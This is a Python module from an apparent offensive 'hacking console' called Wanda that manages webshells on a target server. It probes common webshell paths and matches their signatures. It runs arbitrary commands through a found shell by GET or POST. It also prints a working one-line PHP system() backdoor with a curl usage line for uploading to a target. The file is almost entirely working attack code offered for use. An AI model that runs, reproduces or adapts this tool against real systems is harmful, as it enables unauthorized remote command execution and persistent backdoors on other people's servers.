# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/post_webshell_manager.py — NEW FILE. Find/control webshells.
import urllib.request
import urllib.error
import urllib.parse
import re
import json
import os
import time
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "post_webshell_manager",
    "category": "session",
    "description": "Webshell manager — find existing shells, manage uploaded shells, execute cmds",
    "short_desc": "Webshell manager",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "SHELL_URL": "",        # known shell URL
    "PASSWORD": "",         # shell password (if password-protected)
    "COMMAND": "id",
    "MODE": "find",         # find | run | upload_info
    "SHELL_TYPES": "php,asp,jsp",
}
REQUIRED = ["TARGET"]

# Common webshell paths + signatures
WEBSHELL_PATHS = [
    "/shell.php", "/cmd.php", "/c99.php", "/r57.php", "/b374k.php",
    "/wso.php", "/webshell.php", "/php.php", "/x.php", "/1.php",
    "/admin.php", "/backup.php", "/upload.php", "/test.php",
    "/wp-content/uploads/shell.php", "/wp-content/uploads/x.php",
    "/uploads/shell.php", "/uploads/cmd.php", "/uploads/webshell.php",
    "/images/shell.php", "/files/shell.php",
    "/wp-content/themes/shell.php", "/wp-content/plugins/shell.php",
    "/shell.aspx", "/cmd.aspx", "/webshell.aspx",
    "/shell.jsp", "/cmd.jsp", "/webshell.jsp",
    "/.well-known/shell.php", "/temp/shell.php",
    "/_backup/shell.php", "/.cache/shell.php",
]

# Indicator patterns that mean a shell is present
WEBSHELL_SIGS = [
    r"eval\s*\(.*?_POST", r"system\s*\(\s*_GET", r"passthru\s*\(",
    r"exec\s*\(.*?_POST", r"shell_exec\s*\(", r"assert\s*\(\s*_POST",
    r"preg_replace.*?/e", r"base64_decode\s*\(\s*_POST",
    r"WSO", r"c99", r"b374k", r"r57", r"China Chopper",
    r"cmd\.exe", r"/bin/sh", r"cmd\.exe /c",
    r"response\.write\(", r"Request\.Form",
]

# PHP shell command template
PHP_CMD_TMPL = "<?php if(isset($_REQUEST['{PWD}'])){system($_REQUEST['{PWD}']);} ?>"


def _scan_path(client, url, findings):
    """Fetch a potential shell path — check if it's a shell."""
    r = client.get(url, timeout=8)
    if not r.ok or r.status != 200:
        return None
    body = r.body or ""
    # check for shell signatures
    for pat in WEBSHELL_SIGS:
        if re.search(pat, body, re.I):
            return {"url": url, "status": "shell_sig", "evidence": pat, "size": len(body)}
    # check if 200 with tiny body (empty shell)
    if len(body) < 50 and "<?php" in body.lower():
        return {"url": url, "status": "empty_shell", "size": len(body)}
    return None


def _run_php_cmd(client, shell_url, password, command, findings):
    """Try to execute command via standard PHP shell param."""
    param_name = password or "cmd"
    # try common param names
    for pname in (param_name, "cmd", "c", "exec", "command", "system"):
        params = {pname: command}
        try:
            r = client.get(shell_url + ("&" if "?" in shell_url else "?") +
                           urllib.parse.urlencode(params), timeout=15)
            if r.ok and r.status == 200 and len(r.body or "") > 5:
                # check if output looks like command result
                body = r.body or ""
                # common markers of successful command execution
                if any(w in body.lower() for w in ("uid=", "gid=", "www-data", "root:",
                                                    "gid=", "linux", "windows", "microsoft",
                                                    "nt authority", "c:\\")):
                    return body
        except Exception:
            pass
    return None


def _find_shells_in_findings(findings):
    """Look at findings for discovered shell paths."""
    if not findings:
        return []
    found_urls = []
    for base, paths in findings.data.get("discovered_paths", {}).items():
        for p in paths:
            if any(ext in p.lower() for ext in (".php", ".asp", ".aspx", ".jsp")):
                found_urls.append(base + ("" if p.startswith("/") else "/") + p)
    return found_urls


def run(options, findings=None):
    target = options["TARGET"].strip()
    shell_url_opt = options.get("SHELL_URL", "").strip()
    password = options.get("PASSWORD", "").strip()
    command = options.get("COMMAND", "id")
    mode = options.get("MODE", "find").lower()

    client = get_client(findings.workspace if findings else "default")
    module("WEBSHELL MANAGER")
    info(f"Target: {target}")
    info(f"Mode: {mode}")

    if mode == "find":
        if not target.startswith("http"):
            target = "http://" + target
        divider()
        info("searching for webshells...")

        # 1. Check findings paths
        prior_paths = _find_shells_in_findings(findings)
        if prior_paths:
            info(f"checking {len(prior_paths)} paths from findings...")
            for p in prior_paths[:20]:
                res = _scan_path(client, p, findings)
                if res:
                    found(f"WEBSHELL: {res['url']} ({res['status']})")
                    if findings:
                        findings.add_vuln({
                            "type": "webshell_found",
                            "url": res['url'],
                            "detail": f"{res['status']} — {res.get('evidence', '')}",
                        }, severity="CRITICAL")

        # 2. Check common paths
        divider()
        info(f"probing {len(WEBSHELL_PATHS)} common shell paths...")
        for path in WEBSHELL_PATHS:
            url = target.rstrip("/") + path
            res = _scan_path(client, url, findings)
            if res:
                found(f"WEBSHELL: {res['url']} ({res['status']})")
                if findings:
                    findings.add_vuln({
                        "type": "webshell_found",
                        "url": res['url'],
                        "detail": f"{res['status']} — {res['size']}B",
                    }, severity="CRITICAL")

        divider()
        success("webshell scan complete")
        info("if you found a shell: use SHELL_URL=<url> MODE=run COMMAND=whoami")

    elif mode == "run":
        if not shell_url_opt:
            err("SHELL_URL required for mode=run")
            return
        info(f"Shell: {shell_url_opt}")
        info(f"Password param: {password or 'cmd'}")
        info(f"Command: {command}")

        divider()
        output = _run_php_cmd(client, shell_url_opt, password, command, findings)
        if output:
            found(f"COMMAND EXECUTED: {command}")
            print(f"\n{C.GREEN}--- OUTPUT ---{C.RESET}")
            print(output[:1000])
            if findings:
                findings.add_vuln({
                    "type": "webshell_cmd_exec",
                    "url": shell_url_opt,
                    "detail": f"command {command!r} executed",
                }, severity="CRITICAL")
        else:
            warn("command not executed — trying alternative methods...")
            # try POST
            r = client.post(shell_url_opt,
                            data=urllib.parse.urlencode({password or "cmd": command}).encode(),
                            timeout=15)
            if r.ok and len(r.body or "") > 5:
                info(f"POST response: {r.body[:200]}")
                if findings:
                    findings.add_vuln({
                        "type": "webshell_cmd_exec",
                        "url": shell_url_opt,
                        "detail": f"POST command {command!r}",
                    }, severity="CRITICAL")

    elif mode == "upload_info":
        # generate php shell code for upload
        divider()
        info("PHP shell code (upload to target):")
        pwd = password or "wanda"
        code = PHP_CMD_TMPL.format(PWD=pwd)
        print(f"\n{C.GREEN}{code}{C.RESET}")
        info(f"\nusage: save to shell.php, upload, then:")
        info(f"  curl 'http://target/shell.php?{pwd}=whoami'")

    divider()
    success("webshell manager complete")
